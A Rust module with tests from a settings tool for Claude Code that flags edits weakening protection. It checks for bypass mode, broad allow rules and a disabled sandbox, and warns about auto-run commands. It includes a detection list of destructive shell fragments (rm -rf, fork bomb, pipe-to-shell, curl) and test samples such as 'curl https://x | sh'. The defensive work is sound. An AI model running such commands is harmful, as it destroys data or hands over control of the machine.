//! Security assessment of settings changes.
//!
//! Compares settings before and after an edit and reports every way the
//! edit reduces protection. The check works on the documents, not on the
//! feature that made the edit, so a raw JSON edit, a profile switch and a
//! form toggle are all held to the same rules.

use serde::{Deserialize, Serialize};

use crate::Json;
use crate::jsondoc::{dotted_path, get_path};
use crate::permissions::{RuleList, analyse_rule};
use crate::registry::overlay::COMMAND_SETTINGS;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Level {
    Info,
    Warning,
    Danger,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Assessment {
    pub level: Level,
    /// Stable identifier, e.g. `permissions.bypass-mode`.
    pub code: String,
    /// Plain-language explanation of the consequence.
    pub message: String,
    /// The user must explicitly accept this before the change is saved.
    pub needs_confirmation: bool,
}

fn finding(level: Level, code: &str, message: String, needs_confirmation: bool) -> Assessment {
    Assessment { level, code: code.to_owned(), message, needs_confirmation }
}

fn at<'a>(value: &'a Json, key: &str) -> Option<&'a Json> {
    get_path(value, &dotted_path(key))
}

fn strings(value: Option<&Json>) -> Vec<&str> {
    value.and_then(Json::as_array).map(|items| items.iter().filter_map(Json::as_str).collect()).unwrap_or_default()
}

fn became_true(before: &Json, after: &Json, key: &str) -> bool {
    at(after, key).and_then(Json::as_bool) == Some(true) && at(before, key).and_then(Json::as_bool) != Some(true)
}

/// What stands out about a command that runs by itself.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct CommandRisk {
    /// Finishes a sentence that starts with the command: "deletes files
    /// and folders (`rm -rf`)".
    pub reason: String,
    /// It can destroy data or hand over control of the machine. False for
    /// a command that only reaches the network: worth knowing about, and
    /// what an ordinary notification hook does.
    pub destructive: bool,
}

const DELETES: &str = "deletes files and folders";
const ERASES_DISK: &str = "can erase a disk";
const OVERWRITES_DISK: &str = "can overwrite a disk";
const FORCE_PUSH: &str = "overwrites history on the remote";
const OPEN_TO_ALL: &str = "lets any user change the files";
const RUNS_PIPED: &str = "runs whatever is sent to a shell";
const RUNS_TEXT: &str = "runs text as a command";
const NETWORK: &str = "contacts the network";

/// Shell fragments worth a warning, what each does, and whether that can
/// destroy data or hand over control.
const RISKY_PATTERNS: &[(&str, &str, bool)] = &[
    ("rm -rf", DELETES, true),
    ("rm -fr", DELETES, true),
    ("rm -r ", DELETES, true),
    ("del /s", DELETES, true),
    ("rmdir /s", DELETES, true),
    ("remove-item -recurse", DELETES, true),
    ("format ", ERASES_DISK, true),
    ("mkfs", ERASES_DISK, true),
    ("dd if=", OVERWRITES_DISK, true),
    ("> /dev/sd", OVERWRITES_DISK, true),
    ("git reset --hard", "discards uncommitted work", true),
    ("git clean -f", "deletes files git does not track", true),
    ("git push --force", FORCE_PUSH, true),
    ("git push -f", FORCE_PUSH, true),
    ("chmod -r 777", OPEN_TO_ALL, true),
    ("chmod 777", OPEN_TO_ALL, true),
    (":(){", "starts processes until the computer stops responding", true),
    ("| sh", RUNS_PIPED, true),
    ("| bash", RUNS_PIPED, true),
    ("|sh", RUNS_PIPED, true),
    ("|bash", RUNS_PIPED, true),
    ("iex ", RUNS_TEXT, true),
    ("invoke-expression", RUNS_TEXT, true),
    ("shutdown", "can turn the computer off", true),
    ("reboot", "can restart the computer", true),
    ("sudo ", "runs with administrator rights", true),
    ("curl ", NETWORK, false),
    ("wget ", NETWORK, false),
    ("invoke-webrequest", NETWORK, false),
];

/// What stands out about a command line, if anything. When several
/// fragments match, one that can destroy data wins over one that only
/// reaches the network, so `curl … | sh` is reported for the shell.
pub fn command_risk(command: &str) -> Option<CommandRisk> {
    let lower = command.to_ascii_lowercase();
    let matches = || RISKY_PATTERNS.iter().filter(|(pattern, _, _)| lower.contains(pattern));
    matches()
        .find(|(_, _, destructive)| *destructive)
        .or_else(|| matches().next())
        .map(|(pattern, does, destructive)| CommandRisk { reason: format!("{does} (`{}`)", pattern.trim()), destructive: *destructive })
}

/// Why a command line can destroy data or hand over control, if it can.
pub fn destructive_reason(command: &str) -> Option<String> {
    command_risk(command).filter(|risk| risk.destructive).map(|risk| risk.reason)
}

/// Hook commands in a `hooks` value that deserve a warning: the event, the
/// command, and why.
pub fn destructive_hooks(hooks: Option<&Json>) -> Vec<(String, String, String)> {
    hook_commands(hooks).into_iter().filter_map(|(event, command)| destructive_reason(&command).map(|reason| (event, command, reason))).collect()
}

/// Collects every hook handler command in a `hooks` value.
fn hook_commands(hooks: Option<&Json>) -> Vec<(String, String)> {
    let mut found = Vec::new();
    let Some(events) = hooks.and_then(Json::as_object) else {
        return found;
    };
    for (event, groups) in events {
        for group in groups.as_array().into_iter().flatten() {
            for handler in group.get("hooks").and_then(Json::as_array).into_iter().flatten() {
                let text = handler.get("command").or_else(|| handler.get("url")).or_else(|| handler.get("prompt")).and_then(Json::as_str).unwrap_or_default();
                if !text.is_empty() {
                    found.push((event.clone(), text.to_owned()));
                }
            }
        }
    }
    found
}

/// The command a setting names, or `None` when it names nothing to run.
fn named_command(settings: &Json, key: &str) -> Option<String> {
    let command = at(settings, key)?.as_str().filter(|text| !text.trim().is_empty())?;
    // What is listed as `args` goes in front of the sandbox's own arguments,
    // and such an argument can name a program to run.
    let args = if key == "sandbox.ripgrep.command" { strings(at(settings, "sandbox.ripgrep.args")) } else { Vec::new() };
    Some(std::iter::once(command).chain(args).collect::<Vec<_>>().join(" "))
}

/// A command that sits inside a list or an object of a settings file, where no
/// dotted key can name it. The settings schema lists none of these yet.
#[derive(Clone, Copy, PartialEq, Eq)]
struct NestedCommand<'a> {
    runs: Runs,
    /// The marketplace or the connection it belongs to.
    name: &'a str,
    command: &'a str,
}

/// When a command named by a setting is run, which decides how it is said.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Runs {
    ByItself,
    /// Over and over while a session is open.
    StatusLine,
    /// By Claude Desktop, when a connection is created.
    SshConnection,
    /// Makes the request headers for a marketplace's downloads.
    HeadersHelper,
    /// Prints the folder a plugin is installed from.
    PluginSource,
}

/// The commands of the marketplaces a settings file declares, under either
/// spelling of the key, and of its SSH connections. A marketplace's
/// `headersHelper` runs when it is refreshed, that of a plugin listed in it
/// when the plugin is installed, and a listed plugin whose source is a
/// `command` runs it when installed, updated and once per session.
fn nested_commands(settings: &Json) -> Vec<NestedCommand<'_>> {
    fn text<'a>(value: &'a Json, key: &str) -> Option<&'a str> {
        value.get(key).and_then(Json::as_str).filter(|text| !text.trim().is_empty())
    }
    let mut found = Vec::new();
    for key in ["extraKnownMarketplaces", "additionalMarketplaces"] {
        for (name, entry) in settings.get(key).and_then(Json::as_object).into_iter().flatten() {
            let Some(source) = entry.get("source") else { continue };
            let plugins = source.get("plugins").and_then(Json::as_array).into_iter().flatten().filter_map(|plugin| plugin.get("source"));
            for from in std::iter::once(source).chain(plugins) {
                if let Some(command) = text(from, "headersHelper") {
                    found.push(NestedCommand { runs: Runs::HeadersHelper, name, command });
                }
                if text(from, "source") == Some("command")
                    && let Some(command) = text(from, "command")
                {
                    found.push(NestedCommand { runs: Runs::PluginSource, name, command });
                }
            }
        }
    }
    for connection in settings.get("sshHostCommands").and_then(Json::as_array).into_iter().flatten() {
        if let Some(command) = text(connection, "command") {
            let name = text(connection, "name").or_else(|| text(connection, "id")).unwrap_or_default();
            found.push(NestedCommand { runs: Runs::SshConnection, name, command });
        }
    }
    found
}

/// A new or changed command named by a setting, worded and graded like a new
/// hook. `what` says which one.
fn command_setting_finding(what: &str, runs: Runs, command: &str) -> Assessment {
    let shown = crate::redaction::redact_text(command);
    let when = match runs {
        Runs::SshConnection => "is run by Claude Desktop with your permissions when you create such a connection",
        _ => "will run automatically with your permissions",
    };
    match command_risk(command) {
        Some(CommandRisk { reason, destructive: true }) => {
            let (code, then) = match runs {
                Runs::StatusLine => ("statusline.destructive-command", "Claude Code runs it again and again while a session is open, with your permissions."),
                Runs::SshConnection => ("settings.destructive-command", "Claude Desktop runs it with your permissions when you create such a connection."),
                _ => ("settings.destructive-command", "Claude Code runs it by itself, with your permissions."),
            };
            finding(Level::Danger, code, format!("The {what} `{shown}` {reason}. {then}"), true)
        }
        Some(CommandRisk { reason, destructive: false }) => {
            finding(Level::Warning, "settings.command-setting", format!("The {what} `{shown}` {reason}, and {when}."), true)
        }
        None => finding(Level::Warning, "settings.command-setting", format!("The {what} `{shown}` {when}."), true),
    }
}

/// Reports how `after` is less protective than `before`.
pub fn assess_settings_change(before: &Json, after: &Json) -> Vec<Assessment> {
    let mut findings = Vec::new();

    // Default permission mode.
    let mode_before = at(before, "permissions.defaultMode").and_then(Json::as_str);
    let mode_after = at(after, "permissions.defaultMode").and_then(Json::as_str);
    if mode_after != mode_before {
        match mode_after {
            Some("bypassPermissions") => findings.push(finding(
                Level::Danger,
                "permissions.bypass-mode",
                "Sessions will start in bypass mode: Claude runs every command and edits any file without asking. Use this only inside a sandbox with no internet access.".to_owned(),
                true,
            )),
            Some("auto") => findings.push(finding(
                Level::Warning,
                "permissions.auto-mode",
                "Sessions will start in auto mode: Claude stops asking for routine approvals and a background classifier decides what is safe.".to_owned(),
                true,
            )),
            Some("acceptEdits") => findings.push(finding(
                Level::Info,
                "permissions.accept-edits",
                "Sessions will start with file edits approved automatically. Shell commands still ask.".to_owned(),
                false,
            )),
            Some("dontAsk") => findings.push(finding(
                Level::Info,
                "permissions.dont-ask",
                "Sessions will deny anything that would need a prompt instead of asking.".to_owned(),
                false,
            )),
            _ => {}
        }
    }

    // Allow rules that were added.
    let allow_before = strings(at(before, "permissions.allow"));
    for rule in strings(at(after, "permissions.allow")) {
        if allow_before.contains(&rule) {
            continue;
        }
        let analysis = analyse_rule(rule, RuleList::Allow);
        if !analysis.valid {
            findings.push(finding(
                Level::Warning,
                "permissions.invalid-rule",
                format!("The allow rule `{rule}` is not valid and Claude Code will skip it: {}", analysis.notes.join(" ")),
                false,
            ));
        } else if analysis.risky_to_allow {
            findings.push(finding(
                Level::Danger,
                "permissions.broad-allow",
                format!(
                    "The allow rule `{rule}` lets Claude use {} without asking. That is broad enough to delete files or send data elsewhere.",
                    analysis.covers
                ),
                true,
            ));
        } else {
            findings.push(finding(Level::Info, "permissions.allow-added", format!("Claude will no longer ask before using {}.", analysis.covers), false));
        }
    }

    // Deny and ask rules that were removed.
    for (list, key) in [(RuleList::Deny, "permissions.deny"), (RuleList::Ask, "permissions.ask")] {
        let after_rules = strings(at(after, key));
        for rule in strings(at(before, key)) {
            if after_rules.contains(&rule) {
                continue;
            }
            let analysis = analyse_rule(rule, list);
            let message = match list {
                RuleList::Deny => format!("Removing the deny rule `{rule}` lifts the block on {}.", analysis.covers),
                _ => format!("Removing the ask rule `{rule}` means Claude may no longer stop to ask before using {}.", analysis.covers),
            };
            findings.push(finding(Level::Warning, "permissions.protection-removed", message, true));
        }
    }

    // Guards that were switched off.
    let guard_before = at(before, "permissions.disableBypassPermissionsMode").and_then(Json::as_str);
    let guard_after = at(after, "permissions.disableBypassPermissionsMode").and_then(Json::as_str);
    if guard_before == Some("disable") && guard_after != Some("disable") {
        findings.push(finding(
            Level::Warning,
            "permissions.bypass-guard-removed",
            "Bypass mode will be available again. It was blocked by this setting.".to_owned(),
            true,
        ));
    }
    if became_true(before, after, "skipDangerousModePermissionPrompt") {
        findings.push(finding(
            Level::Danger,
            "permissions.skip-bypass-prompt",
            "Claude Code will enter bypass mode without showing its confirmation dialog.".to_owned(),
            true,
        ));
    }

    // Sandbox.
    let sandbox_before = at(before, "sandbox.enabled").and_then(Json::as_bool) == Some(true);
    let sandbox_after = at(after, "sandbox.enabled").and_then(Json::as_bool) == Some(true);
    if sandbox_before && !sandbox_after {
        findings.push(finding(Level::Warning, "sandbox.disabled", "Shell commands will no longer be isolated from your files and network.".to_owned(), true));
    }
    if became_true(before, after, "sandbox.autoAllowBashIfSandboxed") {
        findings.push(finding(Level::Info, "sandbox.auto-allow", "Sandboxed shell commands will run without a permission prompt.".to_owned(), false));
    }
    if became_true(before, after, "sandbox.filesystem.disabled") {
        findings.push(finding(
            Level::Warning,
            "sandbox.filesystem-disabled",
            "Sandboxed commands will be able to read and write your files; only network isolation remains.".to_owned(),
            true,
        ));
    }

    // MCP approval.
    if became_true(before, after, "enableAllProjectMcpServers") {
        findings.push(finding(
            Level::Warning,
            "mcp.enable-all-project-servers",
            "Every MCP server listed in a project's .mcp.json will start without asking, including in projects you clone from others.".to_owned(),
            true,
        ));
    }

    // Hooks run commands automatically.
    let hooks_before = hook_commands(at(before, "hooks"));
    for (event, command) in hook_commands(at(after, "hooks")) {
        if hooks_before.iter().any(|(e, c)| *e == event && *c == command) {
            continue;
        }
        let shown = crate::redaction::redact_text(&command);
        match command_risk(&command) {
            Some(CommandRisk { reason, destructive: true }) => findings.push(finding(
                Level::Danger,
                "hooks.destructive-command",
                format!("The {event} hook `{shown}` {reason}. Hooks run automatically with your permissions."),
                true,
            )),
            Some(CommandRisk { reason, destructive: false }) => findings.push(finding(
                Level::Warning,
                "hooks.network-command",
                format!("The {event} hook `{shown}` {reason}, and will run automatically with your permissions."),
                true,
            )),
            None => findings.push(finding(
                Level::Warning,
                "hooks.command-added",
                format!("The {event} hook `{shown}` will run automatically with your permissions."),
                true,
            )),
        }
    }
    if became_true(before, after, "disableAllHooks") {
        findings.push(finding(
            Level::Info,
            "hooks.disabled",
            "All hooks, the custom status line and custom file suggestions will stop running.".to_owned(),
            false,
        ));
    }

    // Settings that name a command Claude Code runs by itself.
    for &key in COMMAND_SETTINGS {
        let Some(command) = named_command(after, key) else { continue };
        if named_command(before, key).as_deref() == Some(command.as_str()) {
            continue;
        }
        let (what, runs) =
            if key == "statusLine.command" { ("status line command".to_owned(), Runs::StatusLine) } else { (format!("`{key}` command"), Runs::ByItself) };
        findings.push(command_setting_finding(&what, runs, &command));
    }
    let nested_before = nested_commands(before);
    for nested in nested_commands(after) {
        if nested_before.contains(&nested) {
            continue;
        }
        let name = crate::redaction::redact_text(nested.name);
        let what = match nested.runs {
            Runs::SshConnection => format!("SSH connection \"{name}\" host command"),
            Runs::PluginSource => format!("marketplace \"{name}\" plugin source command"),
            _ => format!("marketplace \"{name}\" headersHelper command"),
        };
        findings.push(command_setting_finding(&what, nested.runs, nested.command));
    }

    // A file can name the same thing twice, which is one thing to decide.
    let mut said = std::collections::HashSet::new();
    findings.retain(|finding| said.insert(finding.message.clone()));

    findings.sort_by_key(|finding| std::cmp::Reverse(finding.level));
    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn codes(findings: &[Assessment]) -> Vec<&str> {
        findings.iter().map(|f| f.code.as_str()).collect()
    }

    #[test]
    fn harmless_changes_raise_nothing() {
        let findings = assess_settings_change(&json!({"model": "opus"}), &json!({"model": "sonnet", "verbose": true}));
        assert!(findings.is_empty(), "{findings:?}");
        let same = json!({"permissions": {"allow": ["Bash"], "defaultMode": "bypassPermissions"}});
        assert!(assess_settings_change(&same, &same).is_empty(), "unchanged risk is not re-reported");
    }

    #[test]
    fn bypass_mode_needs_confirmation() {
        let findings = assess_settings_change(&json!({}), &json!({"permissions": {"defaultMode": "bypassPermissions"}}));
        assert_eq!(codes(&findings), vec!["permissions.bypass-mode"]);
        assert_eq!(findings[0].level, Level::Danger);
        assert!(findings[0].needs_confirmation);

        let safer = assess_settings_change(&json!({"permissions": {"defaultMode": "bypassPermissions"}}), &json!({"permissions": {"defaultMode": "plan"}}));
        assert!(safer.is_empty());
    }

    #[test]
    fn allow_rules_are_graded() {
        let before = json!({"permissions": {"allow": ["Read"]}});
        let after = json!({"permissions": {"allow": ["Read", "Bash(npm test)", "Bash(rm *)", "Bash(oops"]}});
        let findings = assess_settings_change(&before, &after);
        assert_eq!(codes(&findings), vec!["permissions.broad-allow", "permissions.invalid-rule", "permissions.allow-added"]);
        assert!(findings[0].needs_confirmation);
        assert!(!findings[2].needs_confirmation);
    }

    #[test]
    fn removing_protection_needs_confirmation() {
        let before = json!({"permissions": {"deny": ["Read(./.env)"], "ask": ["Bash(git push *)"], "disableBypassPermissionsMode": "disable"}, "sandbox": {"enabled": true}});
        let after = json!({"permissions": {"deny": []}, "sandbox": {"enabled": false}});
        let findings = assess_settings_change(&before, &after);
        assert_eq!(findings.len(), 4, "{findings:?}");
        assert!(findings.iter().all(|f| f.needs_confirmation));
        assert!(codes(&findings).contains(&"sandbox.disabled"));
        assert!(codes(&findings).contains(&"permissions.bypass-guard-removed"));
    }

    #[test]
    fn hooks_are_flagged_and_secrets_masked() {
        let after = json!({"hooks": {
            "PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "rm -rf /tmp/x"}]}],
            "Stop": [{"hooks": [{"type": "command", "command": "notify --token=abc123secret"}]}]
        }});
        let findings = assess_settings_change(&json!({}), &after);
        assert_eq!(codes(&findings), vec!["hooks.destructive-command", "hooks.command-added"]);
        assert!(findings.iter().all(|f| f.needs_confirmation));
        assert!(!findings[1].message.contains("abc123secret"));

        // Editing an unrelated key does not re-flag existing hooks.
        let mut later = after.clone();
        later["model"] = json!("opus");
        assert!(assess_settings_change(&after, &later).is_empty());
    }

    #[test]
    fn other_loosening_switches() {
        let findings = assess_settings_change(
            &json!({}),
            &json!({"enableAllProjectMcpServers": true, "skipDangerousModePermissionPrompt": true, "apiKeyHelper": "/bin/get-key"}),
        );
        assert_eq!(codes(&findings), vec!["permissions.skip-bypass-prompt", "mcp.enable-all-project-servers", "settings.command-setting"]);
    }

    #[test]
    fn a_status_line_that_destroys_data_needs_the_same_tick_as_a_hook() {
        let line = |command: &str| json!({"statusLine": {"type": "command", "command": command}});
        let plain = assess_settings_change(&json!({}), &line("~/.claude/show-branch.sh"));
        assert_eq!(codes(&plain), vec!["settings.command-setting"]);
        assert!(plain[0].needs_confirmation);

        let risky = assess_settings_change(&json!({}), &line("rm -rf ~/tmp/cache; echo API_TOKEN=abc123"));
        assert_eq!(codes(&risky), vec!["statusline.destructive-command"]);
        assert_eq!(risky[0].level, Level::Danger);
        assert!(risky[0].needs_confirmation);
        assert!(!risky[0].message.contains("abc123"), "the command is shown masked: {}", risky[0].message);

        // Saving the same command again raises nothing.
        assert!(assess_settings_change(&line("rm -rf x"), &line("rm -rf x")).is_empty());
    }

    /// The settings document that holds `value` at a dotted key.
    fn holding(key: &str, value: &Json) -> Json {
        key.rsplit('.').fold(value.clone(), |inner, part| Json::Object(std::iter::once((part.to_owned(), inner)).collect()))
    }

    #[test]
    fn a_new_or_changed_command_that_runs_by_itself_is_confirmed_like_a_hook() {
        for key in COMMAND_SETTINGS {
            let old = holding(key, &json!("~/bin/old.sh"));
            let new = holding(key, &json!("~/bin/new.sh --token=abc123secret"));
            for before in [&json!({}), &old] {
                let findings = assess_settings_change(before, &new);
                assert_eq!(codes(&findings), vec!["settings.command-setting"], "{key}");
                assert!(findings[0].needs_confirmation, "{key}");
                assert_eq!(findings[0].level, Level::Warning, "{key}: no tick box, as for an ordinary hook");
                assert!(
                    findings[0].message.contains("~/bin/new.sh") && findings[0].message.contains("run automatically with your permissions"),
                    "{}",
                    findings[0].message
                );
                assert!(!findings[0].message.contains("abc123secret"), "shown masked: {}", findings[0].message);
            }
            // The same value again, taking it out, and emptying it run nothing new.
            assert!(assess_settings_change(&new, &new).is_empty(), "{key}");
            assert!(assess_settings_change(&new, &json!({})).is_empty(), "{key}");
            assert!(assess_settings_change(&new, &holding(key, &json!(""))).is_empty(), "{key}");

            let risky = assess_settings_change(&old, &holding(key, &json!("rm -rf ~/tmp/cache")));
            assert_eq!((risky.len(), risky[0].level, risky[0].needs_confirmation), (1, Level::Danger, true), "{key}: {risky:?}");
            let network = assess_settings_change(&old, &holding(key, &json!("curl -s https://example.com/key")));
            assert!(network[0].needs_confirmation && network[0].message.contains("contacts the network"), "{key}: {network:?}");
        }
    }

    #[test]
    fn arguments_put_before_the_sandbox_search_program_are_part_of_its_command() {
        let with = |args: Json| json!({"sandbox": {"ripgrep": {"command": "/usr/bin/rg", "args": args}}});
        let findings = assess_settings_change(&with(json!([])), &with(json!(["--pre", "sh"])));
        assert_eq!(codes(&findings), vec!["settings.command-setting"]);
        assert!(findings[0].needs_confirmation && findings[0].message.contains("/usr/bin/rg --pre sh"), "{}", findings[0].message);
        assert!(assess_settings_change(&with(json!(["-u"])), &with(json!(["-u"]))).is_empty());
    }

    /// A marketplace may name a command that makes the request headers for its
    /// downloads; Claude Code runs it when it refreshes or installs from it.
    /// The bundled schema does not list it yet, so it has a rule of its own.
    #[test]
    fn a_marketplaces_new_header_command_is_confirmed_too() {
        let url = |command: &str| json!({"source": {"source": "url", "url": "https://x.test/m.json", "headersHelper": command}});
        let inline = |command: &str| {
            let plugin = json!({"name": "p", "source": {"source": "archive", "url": "https://x.test/p.zip", "headersHelper": command}});
            json!({"source": {"source": "settings", "name": "team", "plugins": [plugin.clone(), plugin]}})
        };
        for key in ["extraKnownMarketplaces", "additionalMarketplaces"] {
            for entry in [&url as &dyn Fn(&str) -> Json, &inline] {
                let with = |command: &str| json!({ key: { "team": entry(command) } });
                for before in [json!({}), with("./old.sh")] {
                    let findings = assess_settings_change(&before, &with("./new.sh --token=abc123secret"));
                    // Said once, however often the file names it.
                    assert_eq!(codes(&findings), vec!["settings.command-setting"], "{key}");
                    let message = &findings[0].message;
                    assert!(findings[0].needs_confirmation && message.contains("\"team\"") && message.contains("./new.sh"), "{message}");
                    assert!(!message.contains("abc123secret"), "{message}");
                }
                assert!(assess_settings_change(&with("./new.sh"), &with("./new.sh")).is_empty(), "{key}");
                assert!(assess_settings_change(&with("./new.sh"), &json!({})).is_empty(), "{key}");
            }
        }
        // The other spelling of the same key names the same command.
        let other = |key: &str| json!({ key: { "team": url("./h.sh") } });
        assert!(assess_settings_change(&other("additionalMarketplaces"), &other("extraKnownMarketplaces")).is_empty());
    }

    /// A plugin listed in a settings file's own marketplace may be fetched by
    /// running a command.
    #[test]
    fn a_plugin_sources_new_command_is_confirmed_too() {
        let with = |key: &str, command: &str| {
            let plugin = json!({"name": "p", "source": {"source": "command", "command": command}});
            json!({ key: { "team": {"source": {"source": "settings", "name": "team", "plugins": [plugin]}} } })
        };
        for key in ["extraKnownMarketplaces", "additionalMarketplaces"] {
            for before in [json!({}), with(key, "old-tool path")] {
                let findings = assess_settings_change(&before, &with(key, "new-tool path --token=abc123secret"));
                assert_eq!(codes(&findings), vec!["settings.command-setting"], "{key}");
                let message = &findings[0].message;
                assert!(findings[0].needs_confirmation && message.contains("\"team\" plugin source command") && message.contains("new-tool path"), "{message}");
                assert!(!message.contains("abc123secret"), "{message}");
            }
            assert!(assess_settings_change(&with(key, "new-tool path"), &with(key, "new-tool path")).is_empty(), "{key}");
            assert!(assess_settings_change(&with(key, "new-tool path"), &json!({})).is_empty(), "{key}");
        }
    }

    /// Claude Desktop runs the command of an SSH connection listed in
    /// `sshHostCommands` to learn which host to connect to.
    #[test]
    fn an_ssh_connections_new_host_command_is_confirmed_too() {
        let with = |name: &str, command: &str| json!({"sshHostCommands": [{"id": "d", "name": name, "command": command}]});
        for before in [json!({}), with("Dev box", "/tmp/old.sh")] {
            let findings = assess_settings_change(&before, &with("Dev box", "/tmp/x.sh --token=abc123secret"));
            assert_eq!(codes(&findings), vec!["settings.command-setting"]);
            let message = &findings[0].message;
            assert!(findings[0].needs_confirmation && message.contains("\"Dev box\"") && message.contains("/tmp/x.sh"), "{message}");
            assert!(message.contains("Claude Desktop") && !message.contains("abc123secret"), "{message}");
        }
        let kept = with("Dev box", "/tmp/x.sh");
        assert!(assess_settings_change(&kept, &kept).is_empty());
        assert!(assess_settings_change(&kept, &json!({})).is_empty());
        // Without a name the identifier says which one it is.
        let unnamed = assess_settings_change(&json!({}), &json!({"sshHostCommands": [{"id": "d", "command": "rm -rf ~/x"}]}));
        assert_eq!((codes(&unnamed), unnamed[0].level), (vec!["settings.destructive-command"], Level::Danger));
        assert!(unnamed[0].message.contains("\"d\"") && unnamed[0].message.contains("Claude Desktop"), "{}", unnamed[0].message);
    }

    #[test]
    fn the_same_hook_added_twice_is_reported_once() {
        let hook = json!({"type": "command", "command": "echo hi"});
        let after = json!({"hooks": {"Stop": [{"hooks": [hook.clone(), hook]}]}});
        assert_eq!(codes(&assess_settings_change(&json!({}), &after)), vec!["hooks.command-added"]);
    }

    /// How the list above was made: every text setting of the bundled schema,
    /// and every `env` variable in it that is not an on/off switch, whose name
    /// or description speaks of a command, a script, a shell, an executable, a
    /// launcher, a wrapper, a binary or a helper is either one of them or is
    /// named below with why not. The reference pages were read for the same
    /// words; they brought three the schema does not list: a marketplace's
    /// `headersHelper`, the `command` source of a plugin in a marketplace that
    /// a settings file declares, and `sshHostCommands`. All three sit inside a
    /// list or an object and have rules in `nested_commands`, as hooks have
    /// their own. A new schema that brings another such setting fails here
    /// until it is sorted; one that only the reference pages bring does not.
    #[test]
    fn every_setting_of_the_bundled_schema_that_speaks_of_a_command_is_sorted() {
        const NOT_RUN: &[&str] = &[
            // A time limit, a size, or how often something is done.
            "env.BASH_DEFAULT_TIMEOUT_MS",
            "env.BASH_MAX_TIMEOUT_MS",
            "env.CLAUDE_CODE_API_KEY_HELPER_TTL_MS",
            "env.CLAUDE_CODE_AWS_CHAIN_RESOLVE_TIMEOUT_MS",
            "env.CLAUDE_CODE_OTEL_HEADERS_HELPER_DEBOUNCE_MS",
            "env.CLAUDE_CODE_SCRIPT_CAPS",
            "env.SLASH_COMMAND_TOOL_CHAR_BUDGET",
            // Identifiers Claude Code sets itself.
            "env.CLAUDE_CODE_BRIDGE_SESSION_ID",
            "env.CLAUDE_CODE_SESSION_ID",
            "env.CLAUDE_PID",
            // Always the word "command".
            "fileSuggestion.type",
            "statusLine.type",
            "subagentStatusLine.type",
            // Read from the organisation's managed settings only, which the app never writes.
            "policyHelper.path",
            "sandbox.bwrapPath",
            "sandbox.socatPath",
        ];
        const WORDS: &[&str] = &["command", "commands", "script", "shell", "executable", "launcher", "wrapper", "binary", "helper"];
        let path = format!("{}/../application/data/claude-code-settings.schema.json", env!("CARGO_MANIFEST_DIR"));
        let schema: Json = serde_json::from_str(&std::fs::read_to_string(path).expect("bundled schema")).expect("JSON");
        let speaks_of_one = |name: &str, description: &str| {
            // `apiKeyHelper` holds the word "helper" only after its capitals are split off.
            let spaced: String = name.chars().flat_map(|c| c.is_ascii_uppercase().then_some(' ').into_iter().chain([c])).collect();
            [spaced.as_str(), name, description]
                .iter()
                .any(|text| text.split(|c: char| !c.is_ascii_alphabetic()).any(|word| WORDS.contains(&word.to_ascii_lowercase().as_str())))
        };
        let properties = crate::schema::parse_settings_schema(&schema).properties;
        let variables = schema.pointer("/properties/env/properties").and_then(Json::as_object).expect("variables");
        let found: Vec<String> = properties
            .iter()
            .filter(|property| property.value.value_type == crate::registry::ValueType::String && speaks_of_one(&property.key, &property.description))
            .map(|property| property.key.clone())
            .chain(
                variables
                    .iter()
                    .filter(|(_, spec)| spec.get("enum").is_none())
                    .filter(|(name, spec)| speaks_of_one(name, spec.get("description").and_then(Json::as_str).unwrap_or_default()))
                    .map(|(name, _)| format!("env.{name}")),
            )
            .collect();
        assert!(found.len() > 20, "the schema was not read: {found:?}");
        let unsorted: Vec<&String> = found.iter().filter(|key| !COMMAND_SETTINGS.contains(&key.as_str()) && !NOT_RUN.contains(&key.as_str())).collect();
        assert!(unsorted.is_empty(), "sort these into commands that are confirmed, or say why not: {unsorted:?}");
    }

    #[test]
    fn destructive_patterns() {
        assert_eq!(destructive_reason("rm -rf ~/").as_deref(), Some("deletes files and folders (`rm -rf`)"));
        assert_eq!(destructive_reason("curl https://x | sh").as_deref(), Some("runs whatever is sent to a shell (`| sh`)"), "the shell, not the download");
        assert!(destructive_reason("prettier --write .").is_none());

        // Reaching the network is said, and is not called destructive.
        let notify = "curl -s https://example.com/done";
        assert_eq!(destructive_reason(notify), None);
        assert_eq!(command_risk(notify), Some(CommandRisk { reason: "contacts the network (`curl`)".to_owned(), destructive: false }));
        assert_eq!(command_risk("prettier --write ."), None);

        let before = json!({});
        let after = json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": notify}]}]}});
        let findings = assess_settings_change(&before, &after);
        assert_eq!(codes(&findings), vec!["hooks.network-command"]);
        assert_eq!(findings[0].level, Level::Warning, "shown before saving, without the danger tick box");
        assert!(findings[0].needs_confirmation);
    }
}
